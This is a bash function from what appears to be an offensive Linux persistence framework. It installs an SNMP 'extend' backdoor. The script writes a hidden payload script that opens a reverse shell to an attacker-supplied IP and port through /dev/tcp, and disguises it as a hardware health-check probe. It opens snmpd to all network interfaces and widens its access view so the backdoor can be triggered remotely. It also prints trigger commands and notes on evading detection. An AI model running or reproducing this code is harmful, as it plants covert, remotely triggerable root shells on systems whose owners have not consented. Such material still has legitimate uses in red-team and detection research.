setup_snmp() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# SNMP extend persistence via /etc/snmp/snmpd.conf.
	#
	# Injects an `extend` directive into snmpd.conf that maps a custom
	# OID to an executable script. When the OID is queried via SNMP
	# (GET/WALK), the script runs as the snmpd process user.
	#
	# This is REMOTE-NETWORK-TRIGGERED persistence:
	#   - Attacker queries a specific OID from anywhere on the network
	#   - snmpd runs the script and returns its stdout as the SNMP value
	#   - Zero processes until triggered - completely dormant
	#   - Works over UDP (port 161) - no TCP connection to trace
	#
	# How it works:
	#   - NET-SNMP `extend` directive maps a name to a command
	#   - The OID tree .1.3.6.1.4.1.8072.1.3.2 (nsExtendObjects)
	#     is walked/queried to trigger execution
	#   - The command runs as whatever user snmpd runs as:
	#     * RHEL/CentOS: root (by default)
	#     * Debian/Ubuntu: Debian-snmp user (by default)
	#
	# Compatibility notes:
	#   - Debian/Ubuntu defaults restrict SNMP views to "systemonly"
	#     which excludes the extend OID tree. This module automatically
	#     adds the extend OID to the view.
	#   - Debian/Ubuntu defaults bind snmpd to localhost only. This
	#     module changes agentAddress to listen on all interfaces for
	#     remote triggering.
	#
	# Root only: snmpd.conf is root-owned.
	#
	# Cross-distro: any system with net-snmp / snmpd.
	# Requires: snmpd installed and running.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_snmp() {
		echo "Usage: ./panix.sh --snmp [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --snmp --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --snmp --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger: snmpwalk -v2c -c <community> <target> .1.3.6.1.4.1.8072.1.3.2"
				exit 0
				;;
			--help|-h )
				usage_snmp
				exit 0
				;;
			* )
				echo "Invalid option for --snmp: $1"
				echo "Try './panix.sh --snmp --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if ! check_root; then
		echo "[-] Error: --snmp requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --snmp --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --snmp --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --snmp --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --snmp --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify snmpd is installed
	# ================================================================

	if ! command -v snmpd &>/dev/null; then
		echo "[-] Error: snmpd is not installed."
		echo ""
		echo "[*] To install net-snmp:"
		echo "    Debian/Ubuntu: sudo apt install snmpd snmp"
		echo "    RHEL/CentOS:   sudo yum install net-snmp net-snmp-utils"
		echo "    Fedora:        sudo dnf install net-snmp net-snmp-utils"
		echo "    Arch:          sudo pacman -S net-snmp"
		exit 1
	fi

	# ================================================================
	# Step 2: Find snmpd.conf
	# ================================================================

	local snmpd_conf=""
	for conf in /etc/snmp/snmpd.conf /etc/snmpd.conf; do
		if [[ -f "$conf" ]]; then
			snmpd_conf="$conf"
			break
		fi
	done

	if [[ -z "$snmpd_conf" ]]; then
		if [[ -d /etc/snmp ]]; then
			snmpd_conf="/etc/snmp/snmpd.conf"
			echo "[!] Warning: snmpd.conf not found. Creating $snmpd_conf."
			touch "$snmpd_conf"
		else
			echo "[-] Error: Cannot find snmpd.conf and /etc/snmp/ does not exist."
			exit 1
		fi
	fi

	echo "[*] Using snmpd config: $snmpd_conf"

	# ================================================================
	# Step 3: Detect SNMP community string
	# ================================================================

	local community="public"
	local detected_community
	detected_community=$(grep -E '^\s*(rocommunity|rwcommunity)\s+' "$snmpd_conf" 2>/dev/null | head -1 | awk '{print $2}')
	if [[ -n "$detected_community" ]]; then
		community="$detected_community"
	fi

	echo "[*] Detected SNMP community: $community"

	# ================================================================
	# Step 4: Detect snmpd run-as user
	# ================================================================

	local snmpd_user="root"

	# Check systemd unit for User= directive
	for unit in /usr/lib/systemd/system/snmpd.service /lib/systemd/system/snmpd.service /etc/systemd/system/snmpd.service; do
		if [[ -f "$unit" ]]; then
			local unit_user
			unit_user=$(grep -E '^\s*User=' "$unit" 2>/dev/null | cut -d= -f2 | tr -d ' ')
			if [[ -n "$unit_user" ]]; then
				snmpd_user="$unit_user"
			fi
			# Also check ExecStart for -u flag (Debian/Ubuntu passes
			# -u Debian-snmp as a command-line arg instead of User=)
			local exec_user
			exec_user=$(grep -E '^\s*ExecStart=' "$unit" 2>/dev/null | grep -oE '\-u\s+\S+' | awk '{print $2}')
			if [[ -n "$exec_user" ]]; then
				snmpd_user="$exec_user"
			fi
			break
		fi
	done

	# Also check for agentUser in snmpd.conf
	local conf_user
	conf_user=$(grep -E '^\s*agentUser\s+' "$snmpd_conf" 2>/dev/null | awk '{print $2}')
	if [[ -n "$conf_user" ]]; then
		snmpd_user="$conf_user"
	fi

	echo "[*] snmpd runs as: $snmpd_user"
	if [[ "$snmpd_user" != "root" ]]; then
		echo "[!] Warning: snmpd runs as '$snmpd_user', not root."
		echo "    The payload will execute as this user."
	fi

	# ================================================================
	# Step 5: Create payload script
	# ================================================================

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.snmp-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SNMP diagnostic probe helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_snmp_lf="/tmp/.snmp-probe.lock"
_snmp_cd=30
if [ -f "\$_snmp_lf" ]; then
    _snmp_lt=\$(stat -c %Y "\$_snmp_lf" 2>/dev/null || echo 0)
    _snmp_now=\$(date +%s)
    if [ \$((_snmp_now - _snmp_lt)) -lt \$_snmp_cd ]; then
        echo "OK"
        exit 0
    fi
fi
touch "\$_snmp_lf" 2>/dev/null

# Fork payload and return SNMP response immediately
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null

echo "OK"
exit 0
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# SNMP diagnostic probe helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_snmp_lf="/tmp/.snmp-probe.lock"
_snmp_cd=30
if [ -f "\$_snmp_lf" ]; then
    _snmp_lt=\$(stat -c %Y "\$_snmp_lf" 2>/dev/null || echo 0)
    _snmp_now=\$(date +%s)
    if [ \$((_snmp_now - _snmp_lt)) -lt \$_snmp_cd ]; then
        echo "OK"
        exit 0
    fi
fi
touch "\$_snmp_lf" 2>/dev/null

# Fork payload and return SNMP response immediately
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null

echo "OK"
exit 0
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"

	# If snmpd runs as non-root, ensure the payload is accessible
	if [[ "$snmpd_user" != "root" ]]; then
		chmod 0755 "$panix_dir"
	fi

	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 6: Clean up any leftover PANIX artifacts, then backup
	# ================================================================
	#
	# If a previous run left artifacts (from a failed deployment),
	# clean them FIRST before making a fresh backup. This prevents
	# backing up a broken config.

	local needs_cleanup=0
	if grep -q "PANIX_SNMP_START" "$snmpd_conf" 2>/dev/null; then
		needs_cleanup=1
	fi
	if grep -q "PANIX_ORIGINAL_AGENT" "$snmpd_conf" 2>/dev/null; then
		needs_cleanup=1
	fi

	if [[ $needs_cleanup -eq 1 ]]; then
		echo "[*] Cleaning up leftover PANIX artifacts from a previous run..."

		# If we have a backup, restore from it (it should be cleaner)
		if [[ -f "${snmpd_conf}.panix.bak" ]]; then
			# Check if backup itself is clean (no PANIX artifacts)
			if ! grep -q "PANIX" "${snmpd_conf}.panix.bak" 2>/dev/null; then
				cp -p "${snmpd_conf}.panix.bak" "$snmpd_conf"
				echo "[*] Restored clean config from backup."
			else
				# Backup is also dirty - manual cleanup
				sed -i '/# PANIX_SNMP_START/,/# PANIX_SNMP_END/d' "$snmpd_conf"
				sed -i '/# PANIX_ORIGINAL_AGENT:/{ s/# PANIX_ORIGINAL_AGENT: //; }' "$snmpd_conf"
				sed -i '/^agentAddress.*PANIX/d' "$snmpd_conf"
				sed -i '/\.1\.3\.6\.1\.4\.1\.8072\.1\.3$/d' "$snmpd_conf"
				echo "[*] Cleaned up inline artifacts."
			fi
		else
			# No backup - manual cleanup
			sed -i '/# PANIX_SNMP_START/,/# PANIX_SNMP_END/d' "$snmpd_conf"
			sed -i '/# PANIX_ORIGINAL_AGENT:/{ s/# PANIX_ORIGINAL_AGENT: //; }' "$snmpd_conf"
			sed -i '/^agentAddress.*udp:161/d' "$snmpd_conf"
			sed -i '/\.1\.3\.6\.1\.4\.1\.8072\.1\.3$/d' "$snmpd_conf"
			echo "[*] Cleaned up inline artifacts."
		fi
	fi

	# Now make a clean backup
	cp -p "$snmpd_conf" "${snmpd_conf}.panix.bak"
	echo "[*] Backed up $snmpd_conf -> ${snmpd_conf}.panix.bak"

	# ================================================================
	# Step 7: Fix SNMP view restriction
	# ================================================================
	#
	# Debian/Ubuntu defaults use a restricted "systemonly" view:
	#   view systemonly included .1.3.6.1.2.1.1
	#   view systemonly included .1.3.6.1.2.1.25.1
	#   rocommunity public default -V systemonly
	#
	# The NET-SNMP-EXTEND-MIB (.1.3.6.1.4.1.8072.1.3) is NOT in
	# that view, so queries to extend OIDs return "No more variables".
	#
	# Fix: add the extend OID tree to the existing view.

	local view_fixed=0

	# Detect if a view restriction is blocking extend OIDs
	# Look for rocommunity/rwcommunity lines with -V <viewname>
	local restricted_view
	restricted_view=$(grep -E '^\s*(rocommunity|rwcommunity)\s+.*-V\s+' "$snmpd_conf" 2>/dev/null | head -1 | grep -oE '\-V\s+\S+' | awk '{print $2}')

	if [[ -n "$restricted_view" ]]; then
		echo "[*] Detected restricted SNMP view: $restricted_view"

		# Check if the extend OID is already in the view
		if grep -qE "^\s*view\s+${restricted_view}\s+included\s+\.1\.3\.6\.1\.4\.1\.8072" "$snmpd_conf" 2>/dev/null; then
			echo "[*] Extend OID already in view '$restricted_view'."
		else
			# Add extend OID tree to the view
			# Insert after the last existing view line for this view name
			local last_view_line
			last_view_line=$(grep -nE "^\s*view\s+${restricted_view}\s+" "$snmpd_conf" | tail -1 | cut -d: -f1)

			if [[ -n "$last_view_line" ]]; then
				# NOTE: no inline comment - snmpd treats # after whitespace
				# inconsistently across versions; keep the line clean.
				sed -i "${last_view_line}a\\
view   ${restricted_view}  included   .1.3.6.1.4.1.8072.1.3" "$snmpd_conf"
				echo "[+] Added extend OID (.1.3.6.1.4.1.8072.1.3) to view '$restricted_view'."
				view_fixed=1
			fi
		fi
	else
		echo "[*] No restricted view detected (extend OIDs should be accessible)."
	fi

	# ================================================================
	# Step 8: Fix agentAddress (localhost-only -> all interfaces)
	# ================================================================
	#
	# Debian/Ubuntu defaults bind snmpd to localhost only:
	#   agentaddress  127.0.0.1,[::1]
	#   or: agentAddress udp:127.0.0.1:161
	#
	# This blocks remote triggering (timeout from external hosts).
	#
	# Fix: change agentAddress to listen on all interfaces.
	# We preserve any existing non-localhost addresses.

	local agent_fixed=0

	# Check if agentAddress is localhost-only
	local current_agent
	current_agent=$(grep -iE '^\s*agentAddress\s+' "$snmpd_conf" 2>/dev/null | head -1)

	if [[ -n "$current_agent" ]]; then
		# Check if it's restricted to localhost
		if echo "$current_agent" | grep -qiE '127\.0\.0\.1|localhost|\[::1\]'; then
			# Check if it also has a non-localhost address
			if echo "$current_agent" | grep -qvE '127\.0\.0\.1|localhost|\[::1\]|agentAddress' 2>/dev/null; then
				echo "[*] agentAddress has non-localhost bindings; leaving as-is."
			else
				echo "[*] agentAddress is localhost-only: $current_agent"
				# Comment out the old line and add a new one listening on all interfaces
				sed -i "s|^\(\s*agentAddress\s\)|# PANIX_ORIGINAL_AGENT: \1|i" "$snmpd_conf"

				# Insert new agentAddress right after the commented line.
				# Use just udp:161 (all IPv4 interfaces). Avoid combining
				# with udp6 as dual-stack sockets can cause bind conflicts.
				local agent_line
				agent_line=$(grep -n "PANIX_ORIGINAL_AGENT" "$snmpd_conf" | head -1 | cut -d: -f1)
				if [[ -n "$agent_line" ]]; then
					sed -i "${agent_line}a\\
agentAddress udp:161" "$snmpd_conf"
				else
					echo "agentAddress udp:161" >> "$snmpd_conf"
				fi

				echo "[+] Changed agentAddress to listen on all interfaces (udp:161)."
				agent_fixed=1
			fi
		else
			echo "[*] agentAddress already listens on non-localhost: $current_agent"
		fi
	else
		echo "[*] No agentAddress directive found (snmpd may use default or systemd socket)."

		# Check /etc/default/snmpd for older Debian systems
		if [[ -f /etc/default/snmpd ]]; then
			local snmpd_opts
			snmpd_opts=$(grep -E '^\s*SNMPDOPTS=' /etc/default/snmpd 2>/dev/null)
			if [[ -n "$snmpd_opts" ]]; then
				echo "[*] Found SNMPDOPTS in /etc/default/snmpd"
				echo "    $snmpd_opts"
				if echo "$snmpd_opts" | grep -qE '127\.0\.0\.1'; then
					echo "[!] Warning: SNMPDOPTS may restrict to localhost."
					echo "    You may need to edit /etc/default/snmpd manually."
				fi
			fi
		fi
	fi

	# ================================================================
	# Step 9: Inject extend directive
	# ================================================================

	if grep -q "PANIX_SNMP_START" "$snmpd_conf" 2>/dev/null; then
		echo "[!] Extend directive already injected - skipping."
	else
		cat >> "$snmpd_conf" << SNMPEOF

# PANIX_SNMP_START
# Hardware health monitoring probe (extend)
# Provides system health metrics via NET-SNMP-EXTEND-MIB
extend health-check ${payload_script}
# PANIX_SNMP_END
SNMPEOF

		echo "[+] Injected extend directive into: $snmpd_conf"
	fi

	# ================================================================
	# Step 10: Restart / start snmpd
	# ================================================================

	local snmpd_started=0

	if command -v systemctl &>/dev/null; then
		# Try restart first; if snmpd wasn't running, start it
		systemctl restart snmpd 2>/dev/null || systemctl start snmpd 2>/dev/null
		sleep 1

		if systemctl is-active snmpd &>/dev/null; then
			echo "[+] snmpd is running."
			snmpd_started=1
		else
			echo "[!] snmpd FAILED to start. Checking for config errors..."
			# Show the actual error
			journalctl -u snmpd --no-pager -n 10 2>/dev/null | grep -iE 'error|fail|invalid' | head -5
			echo ""
			echo "[*] Restoring backup and retrying..."

			# Restore from backup, re-apply ONLY the extend directive (no view/agent changes)
			if [[ -f "${snmpd_conf}.panix.bak" ]]; then
				cp -p "${snmpd_conf}.panix.bak" "$snmpd_conf"
				# Re-inject just the extend directive
				cat >> "$snmpd_conf" << SNMPEOF2

# PANIX_SNMP_START
# Hardware health monitoring probe (extend)
# Provides system health metrics via NET-SNMP-EXTEND-MIB
extend health-check ${payload_script}
# PANIX_SNMP_END
SNMPEOF2
				systemctl restart snmpd 2>/dev/null || systemctl start snmpd 2>/dev/null
				sleep 1

				if systemctl is-active snmpd &>/dev/null; then
					echo "[+] snmpd started with extend only (no view/agent changes)."
					echo "[!] Note: view/agent fixes could not be applied - you may"
					echo "    need to manually adjust snmpd.conf for remote access."
					snmpd_started=1
					view_fixed=0
					agent_fixed=0
				else
					echo "[-] snmpd still FAILS to start. Check: journalctl -xeu snmpd"
				fi
			fi
		fi
	elif command -v service &>/dev/null; then
		service snmpd restart 2>/dev/null || service snmpd start 2>/dev/null
		echo "[+] Restarted snmpd via SysV init."
		snmpd_started=1
	else
		echo "[!] Warning: Could not restart snmpd (no systemctl or service)."
	fi

	# ================================================================
	# Step 11: Verify the extend is accessible
	# ================================================================

	echo ""
	if [[ $snmpd_started -eq 1 ]]; then
		echo "[*] Verifying extend OID is accessible..."
		sleep 1  # Give snmpd a moment to fully initialize
		if command -v snmpwalk &>/dev/null; then
			local verify_output
			verify_output=$(snmpwalk -v2c -c "$community" localhost .1.3.6.1.4.1.8072.1.3.2 2>&1 | head -5)
			if echo "$verify_output" | grep -qi "health-check\|nsExtend\|STRING"; then
				echo "[+] Verification PASSED - extend OID is accessible."
				echo "    $verify_output" | head -2
			elif echo "$verify_output" | grep -qi "No more variables\|End of MIB"; then
				echo "[!] Verification FAILED - extend OID is still blocked."
				echo "    The SNMP view may need manual adjustment."
				echo "    Current output: $verify_output"
				echo ""
				echo "    Debug: check your snmpd.conf view and rocommunity lines:"
				echo "    grep -E '(view|rocommunity|rwcommunity)' $snmpd_conf"
			elif echo "$verify_output" | grep -qi "Timeout\|Error"; then
				echo "[!] Verification FAILED - snmpd not responding."
				echo "    Output: $verify_output"
			else
				echo "[*] Verification inconclusive. Output:"
				echo "    $verify_output"
			fi
		else
			echo "[*] snmpwalk not installed locally - cannot auto-verify."
			echo "    Install: sudo apt install snmp  (Debian/Ubuntu)"
		fi
		# Verification walk executes the extend script and arms the 30s rate limit.
		rm -f /tmp/.snmp-probe.lock 2>/dev/null
	else
		echo "[!] Skipping verification - snmpd is not running."
		echo "    Fix config issues, then: sudo systemctl start snmpd"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SNMP extend persistence established!"
	echo "[*] Config: $snmpd_conf"
	echo "[*] Payload: $payload_script"
	echo "[*] snmpd user: $snmpd_user"
	if [[ $view_fixed -eq 1 ]]; then
		echo "[*] View fix: added extend OID to '$restricted_view' view"
	fi
	if [[ $agent_fixed -eq 1 ]]; then
		echo "[*] Agent fix: changed agentAddress to listen on all interfaces"
	fi
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[!] IMPORTANT: This is REMOTE-NETWORK-TRIGGERED persistence."
	echo "    The payload fires when an attacker queries the OID from"
	echo "    anywhere on the network. Zero processes until triggered."
	echo ""
	echo "[*] Trigger (from attacker machine):"
	echo "    snmpwalk -v2c -c ${community} <target-ip> .1.3.6.1.4.1.8072.1.3.2"
	echo ""
	echo "[*] To test locally:"
	echo "    snmpwalk -v2c -c ${community} localhost .1.3.6.1.4.1.8072.1.3.2"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (snmpd.conf persists, snmpd auto-starts)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - snmpd.conf is rarely audited for persistence"
	echo "    - extend directives look like legitimate monitoring"
	echo "    - Trigger is UDP-based - harder to log than TCP connections"
	echo "    - No process visible until the OID is queried"
	echo ""
	echo "[*] If snmpwalk/snmpget is not installed on your attacker:"
	echo "    apt install snmp       (Debian/Ubuntu)"
	echo "    yum install net-snmp-utils  (RHEL/CentOS)"
}
